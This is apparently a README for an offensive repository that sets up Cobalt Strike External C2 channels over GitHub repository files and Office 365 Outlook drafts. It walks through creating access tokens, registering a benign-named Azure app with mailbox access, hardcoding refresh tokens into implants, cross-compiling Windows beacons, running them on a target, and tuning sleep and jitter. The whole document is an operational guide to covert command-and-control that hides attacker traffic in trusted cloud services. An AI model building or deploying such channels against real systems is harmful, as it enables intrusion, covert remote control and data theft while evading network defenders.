# External C2 Suite (GitHub & O365)

This repository contains robust implementations for Cobalt Strike External C2 channels using **GitHub** (via Repository contents) and **Office 365** (via Outlook Drafts).

It is designed to be a "drop-in" External C2 solution with minimal setup.

## 1. Prerequisites

Before you begin, ensure you have the following:

### Tools
-   **Cobalt Strike**: You need a licensed version of Cobalt Strike (Team Server & Client).
-   **Python 3**: For running the controllers (`pip install requests`).
-   **C Compiler**: `MinGW-w64` is recommended for cross-compiling windows binaries on Linux/macOS.
    -   *macOS*: `brew install mingw-w64`
    -   *Debian/Kali*: `apt install mingw-w64`

### Dependencies (Libraries)
You will need `libcurl` and `cJSON` available for linking. 
-   **Static Linking** is recommended for portability.
-   Ensure you have the `.a` (static library) files for `curl`, `ssl`, `crypto`, `z`, and `cjson`.

---

## 2. GitHub Channel Setup

### Step 1: GitHub Configuration
1.  Create a **Private Repository** (e.g., `infra-ops`).
2.  Generate a **Personal Access Token (PAT)**:
    -   Go to Settings -> Developer Settings -> Personal Access Tokens -> Tokens (Classic).
    -   Scope: `repo` (Full control of private repositories).
    -   **Save this token immediately.**

### Step 2: Controller Configuration
Open `server/github_controller.py` and edit the configuration block at the top:
```python
# --- CONFIGURATION ---
GITHUB_PAT = "ghp_xxxxxxxxxxxx"  # Your PAT
GH_OWNER = "your-username"       # GitHub Username
GH_REPO = "infra-ops"            # Repo Name
```

### Step 3: Beacon Configuration
Open `beacon/github_beacon.c` (or `_hardened.c`) and edit the corresponding macros:
```c
// GitHub Configuration
#define GITHUB_PAT "ghp_xxxxxxxxxxxx"
#define GH_OWNER "your-username"
#define GH_REPO "infra-ops"
```
*Note: Ensure `PIPE_NAME` matches your Cobalt Strike profile if using one.*

---

## 3. Office 365 Channel Setup

### Step 1: Azure AD App Registration
1.  Log in to the **Azure Portal**.
2.  Go to **App Registrations** -> **New Registration**.
    -   Name: `OutlookUpdater` (or something benign).
    -   Supported Types: "Accounts in any organizational directory".
    -   Redirect URI: `http://localhost` (Public client/native).
3.  **API Permissions**:
    -   Add `Microsoft Graph` -> `Delegated permissions`.
    -   Select `Mail.ReadWrite`.
    -   **Grant Admin Consent** for the organization.

### Step 2: Generate Refresh Token
You need a long-lived Refresh Token. You can generate this using Postman or a script:
1.  **Authorize**: `https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=<ID>&response_type=code&scope=offline_access%20Mail.ReadWrite`
2.  **Get Code**: Sign in and grab the `code` parameter from the redirected URL.
3.  **Exchange for Token**: POST to `https://login.microsoftonline.com/common/oauth2/v2.0/token`.

### Step 3: Controller Configuration
Open `server/o365_controller.py`:
```python
# --- CONFIGURATION ---
CLIENT_ID = "xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx"
TENANT_ID = "common" # or specific tenant ID
CLIENT_SECRET = "..." # If using Web App flow (optional for public client)
USER_ID = "target.user@domain.com" # The mailbox to use
```

### Step 4: Beacon Configuration
Open `beacon/o365_beacon.c`:
```c
// O365 Configuration
#define O365_CLIENT_ID "xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx"
#define O365_TENANT_ID "common"
#define O365_REFRESH_TOKEN "0.AAAA..." # YOUR LONG REFRESH TOKEN HERE
```

---

## 4. Usage Guide

### 1. Start Cobalt Strike
Start your Team Server and connect with the Client.
Create an **External C2 Listener**:
-   **Bind Address**: `0.0.0.0` (or specific interface).
-   **Port**: `2222` (default).

### 2. Start the Controller
On the machine running the Team Server (or one with network access to it):
```bash
# Syntax: python3 <script> <CS_IP> <CS_PORT>
python3 server/github_controller.py 127.0.0.1 2222
```
You should see: `[+] Connected to TS... Waiting for Beacon...`

### 3. Compile and Run Beacon
**Compilation (Cross-Compile for Windows x64):**
```bash
# Basic GitHub Beacon
x86_64-w64-mingw32-gcc -o beacon.exe beacon/github_beacon.c -lcurl -lcjson -lws2_32 -static

# O365 Beacon
x86_64-w64-mingw32-gcc -o o365.exe beacon/o365_beacon.c -lcurl -lcjson -lws2_32 -static
```

**Execution:**
Transfer `.exe` to the target and run.
-   **GitHub**: Controller detects sessions via `<ID>.beb` files in the repo.
-   **O365**: Controller detects sessions via Drafts with Subject `<ID>.beb`.

---

## 5. Developer Guide (Modifying the Code)

### Architecture
-   **Controller**: Polls the cloud service (Github/O365) for new files from the Beacon. When found, it downloads them, decodes (Base64), and sends the data to Cobalt Strike over the TCP socket. It then takes Cobalt Strike's response, encodes it (Base64), and uploads it to the cloud.
-   **Beacon**: Polls the cloud service for tasks. When found, it executes them (injects into CS Beacon), reads the output, encodes it, and uploads it.

### How to Add Features
1.  **Changing Pipe Name**:
    -   Search for `#define PIPE_NAME` in the `.c` files.
    -   Must match your malleable C2 profile or CS default (`\\.\pipe\srvsvc-1-5-5-04843`).
2.  **Adjusting Sleep/Jitter**:
    -   In `o365_beacon.c`, look for `jitter_sleep(5, 20)`. The arguments are `(seconds, variance_percent)`.
    -   In `github_beacon.c`, look for `Sleep(sleep_time)`.
3.  **Changing Config to Dynamic**:
    -   Currently, tokens are hardcoded `#define`. To make them dynamic, change them to `extern char*` and implement a setup function that accepts arguments or reads a config file.

---

## 6. Troubleshooting

### "Beacon 77 byte issue" / Bad Data
-   **Symptom**: Controller says "Sent 48 bytes", Beacon reads 77 bytes and fails.
-   **Cause**: GitHub/Cloud API race condition (eventual consistency).
-   **Fix**: The controller now **DELETES** the old regular file before writing a new task. This forces a fresh write.
-   **Action**: Ensure your Controller is running the latest version from this repo.

### Compilation Errors
-   `fatal error: curl/curl.h: No such file or directory`: You are missing the libcurl development headers. Install `mingw-w64` and ensure the include paths are correct.
-   `undefined reference to 'curl_easy_init'`: You are missing the `-lcurl` flag or the library is not found.

### O365 "Token Expired"
-   **Symptom**: Beacon stops checking in after 1 hour.
-   **Cause**: The Access Token expired, and the Refresh Token logic failed.
-   **Fix**: Ensure `O365_REFRESH_TOKEN` is valid. If it was revoked, generate a new one and recompile. The code automatically exchanges the Refresh Token for a new Access Token when needed.
